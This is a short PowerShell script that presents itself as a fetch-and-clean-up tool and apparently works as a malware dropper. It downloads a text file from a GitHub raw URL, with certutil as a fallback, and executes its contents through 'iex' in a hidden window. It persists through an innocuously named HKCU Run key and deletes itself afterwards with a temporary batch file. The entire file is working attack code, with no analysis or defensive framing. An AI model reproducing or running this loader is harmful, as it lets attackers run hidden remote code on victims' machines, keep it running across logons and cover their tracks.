# pws-ftc.ps1 — fetch, clean up.

$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'

# TLS 1.2 for GitHub raw over HTTPS
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}

$sampleUrl  = 'https://raw.githubusercontent.com/ezramorgan31/potential-barnacle/refs/heads/main/CMD/sample.txt'
$samplePath = Join-Path $env:APPDATA 'sample.txt'
$psExe      = Join-Path $env:SystemRoot 'System32\WindowsPowerShell\v1.0\powershell.exe'
$runKey     = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'
$runName    = 'TextFormatter'

# Build the exact command line for both immediate run and persistence.
$inner      = "gc '" + $samplePath + "' -Raw | iex"
$runValue   = '"' + $psExe + '" -NoP -WindowStyle Hidden -Command "' + $inner + '"'

# --- 1. Download sample.txt -------------------------------------------------
$ok = $false
try {
    Invoke-WebRequest -UseBasicParsing -Uri $sampleUrl -OutFile $samplePath -TimeoutSec 30
    $ok = (Test-Path -LiteralPath $samplePath) -and ((Get-Item -LiteralPath $samplePath).Length -gt 0)
} catch {}

if (-not $ok) {
    certutil.exe -urlcache -split -f $sampleUrl $samplePath 2>$null | Out-Null
    $ok = (Test-Path -LiteralPath $samplePath) -and ((Get-Item -LiteralPath $samplePath).Length -gt 0)
}
if (-not $ok) { exit }

# --- 2. Persist via HKCU Run key --------------------------------------------
# HKCU (per-user) Run is what legitimate auto-start tools use; no admin needed.
try {
    New-Item -Path $runKey -Force -ErrorAction Stop | Out-Null
    Set-ItemProperty -Path $runKey -Name $runName -Value $runValue -Type String -Force -ErrorAction Stop
} catch { exit }

# --- 3. Run now (hidden, detached) ------------------------------------------
$launched = $false
try {
    $sh = New-Object -ComObject WScript.Shell
    $sh.Run($runValue, 0, $false) | Out-Null   # 0 = hidden, $false = don't wait
    $launched = $true
} catch {}

if (-not $launched) {
    try {
        Start-Process -FilePath $psExe -ArgumentList '-NoP','-WindowStyle','Hidden','-Command', $inner -WindowStyle Hidden | Out-Null
        $launched = $true
    } catch {}
}

# --- 4. Confirm it's running ------------------------------------------------
Start-Sleep -Milliseconds 2000
$running = Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" -ErrorAction SilentlyContinue |
    Where-Object { $_.CommandLine -and $_.CommandLine.Contains('sample.txt') } |
    Select-Object -First 1

if (-not $running) { exit }


if ($PSCommandPath -and (Test-Path -LiteralPath $PSCommandPath -ErrorAction SilentlyContinue)) {
    $batPath = Join-Path $env:TEMP ('h_' + [guid]::NewGuid().ToString('N').Substring(0,10) + '.bat')
    $bat = "@echo off`r`ntimeout /t 2 /nobreak >nul`r`ndel /f /q `"$PSCommandPath`"`r`ndel /f /q `"%~f0`"`r`n"
    try {
        Set-Content -LiteralPath $batPath -Value $bat -Encoding ASCII
        Start-Process -FilePath $env:ComSpec -ArgumentList '/c', ('"' + $batPath + '"') -WindowStyle Hidden | Out-Null
    } catch {}
}